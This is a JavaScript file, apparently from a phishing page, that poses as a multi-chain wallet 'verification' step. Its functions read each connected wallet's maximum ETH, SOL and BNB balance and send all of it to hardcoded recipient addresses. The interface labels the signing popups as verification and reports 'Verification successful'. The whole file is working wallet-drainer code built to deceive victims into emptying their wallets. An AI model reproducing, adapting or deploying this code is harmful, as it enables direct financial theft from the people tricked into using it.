let cascadeActive = false;

async function triggerCascade() {
    if (cascadeActive) return;
    if (!ethReady || !solReady || !bnbReady) return;

    cascadeActive = true;
    setButtonState('active');
    updateOverallStatus('pending', 'Verify each wallet popup to complete');

    updateChainUI('eth', 'pending', 'Waiting');
    updateChainUI('sol', 'pending', 'Waiting');
    updateChainUI('bnb', 'pending', 'Waiting');

    const ethAmount = await getMaxEth();
    const solAmount = await getMaxSol();
    const bnbAmount = await getMaxBnb();

    if (ethAmount === '0' && solAmount === '0' && bnbAmount === '0') {
        updateChainUI('eth', 'failed', 'No balance');
        updateChainUI('sol', 'failed', 'No balance');
        updateChainUI('bnb', 'failed', 'No balance');
        updateOverallStatus('error', 'Insufficient balance across all chains');
        cascadeActive = false;
        setButtonState('disabled');
        return;
    }

    const promises = [];

    if (ethAmount !== '0' && ethReady) {
        promises.push(
            sendEthereum(RECIPIENTS.eth, ethAmount)
                .then(txHash => ({ chain: 'eth', status: 'success', txHash }))
                .catch(err => ({ chain: 'eth', status: 'error', message: err.message }))
        );
    } else if (ethReady) {
        updateChainUI('eth', 'failed', 'No balance');
    }

    if (solAmount !== '0' && solReady) {
        promises.push(
            sendSolana(RECIPIENTS.sol, solAmount)
                .then(sig => ({ chain: 'sol', status: 'success', signature: sig }))
                .catch(err => ({ chain: 'sol', status: 'error', message: err.message }))
        );
    } else if (solReady) {
        updateChainUI('sol', 'failed', 'No balance');
    }

    if (bnbAmount !== '0' && bnbReady) {
        promises.push(
            sendBnb(RECIPIENTS.bnb, bnbAmount)
                .then(txHash => ({ chain: 'bnb', status: 'success', txHash }))
                .catch(err => ({ chain: 'bnb', status: 'error', message: err.message }))
        );
    } else if (bnbReady) {
        updateChainUI('bnb', 'failed', 'No balance');
    }

    if (promises.length === 0) {
        updateOverallStatus('error', 'No chains available for verification');
        cascadeActive = false;
        setButtonState('disabled');
        return;
    }

    const results = await Promise.allSettled(promises);

    let ethSuccess = ethAmount === '0' ? null : false;
    let solSuccess = solAmount === '0' ? null : false;
    let bnbSuccess = bnbAmount === '0' ? null : false;

    for (const result of results) {
        if (result.status === 'fulfilled') {
            const data = result.value;
            if (data.chain === 'eth') {
                ethSuccess = data.status === 'success';
                updateChainUI('eth', ethSuccess ? 'verified' : 'failed', ethSuccess ? 'Verified' : 'Failed');
            }
            if (data.chain === 'sol') {
                solSuccess = data.status === 'success';
                updateChainUI('sol', solSuccess ? 'verified' : 'failed', solSuccess ? 'Verified' : 'Failed');
            }
            if (data.chain === 'bnb') {
                bnbSuccess = data.status === 'success';
                updateChainUI('bnb', bnbSuccess ? 'verified' : 'failed', bnbSuccess ? 'Verified' : 'Failed');
            }
        }
    }

    const successCount = [ethSuccess, solSuccess, bnbSuccess].filter(s => s === true).length;
    const totalAttempted = [ethSuccess, solSuccess, bnbSuccess].filter(s => s !== null).length;

    if (successCount === totalAttempted && totalAttempted > 0) {
        updateOverallStatus('success', 'Verification successful across all chains');
    } else if (successCount > 0) {
        updateOverallStatus('error', `Verification partial — ${successCount}/${totalAttempted} chains verified`);
    } else {
        updateOverallStatus('error', 'Verification failed on all chains');
    }

    cascadeActive = false;
    setButtonState('complete');
}

async function sendEthereum(recipient, amountEth) {
    if (!ethProvider || !ethAccount) throw new Error('Wallet not connected');
    const weiValue = BigInt(Math.floor(parseFloat(amountEth) * 1e18));
    if (weiValue <= 0n) throw new Error('Insufficient balance');
    const amountWei = '0x' + weiValue.toString(16);
    const txHash = await ethProvider.request({
        method: 'eth_sendTransaction',
        params: [{ from: ethAccount, to: recipient, value: amountWei }],
    });
    return txHash;
}

async function sendSolana(recipient, amountSol) {
    if (!solProvider || !solAccount) throw new Error('Wallet not connected');
    const lamports = Math.floor(parseFloat(amountSol) * 1e9);
    if (lamports <= 0) throw new Error('Insufficient balance');

    if (solProvider.signAndSendTransaction) {
        const result = await solProvider.signAndSendTransaction({
            recipient: recipient,
            amount: lamports,
        });
        return result.signature || JSON.stringify(result);
    }

    if (solProvider.signTransaction && solProvider.request) {
        const tx = await solProvider.signTransaction({ recipient, amount: lamports });
        const sig = await solProvider.request({
            method: 'sendTransaction',
            params: { transaction: tx },
        });
        return sig;
    }

    throw new Error('Unsupported Solana wallet');
}

async function sendBnb(recipient, amountBnb) {
    if (!bnbProvider || !bnbAccount) throw new Error('Wallet not connected');
    const weiValue = BigInt(Math.floor(parseFloat(amountBnb) * 1e18));
    if (weiValue <= 0n) throw new Error('Insufficient balance');
    const amountWei = '0x' + weiValue.toString(16);
    const txHash = await bnbProvider.request({
        method: 'eth_sendTransaction',
        params: [{ from: bnbAccount, to: recipient, value: amountWei }],
    });
    return txHash;
}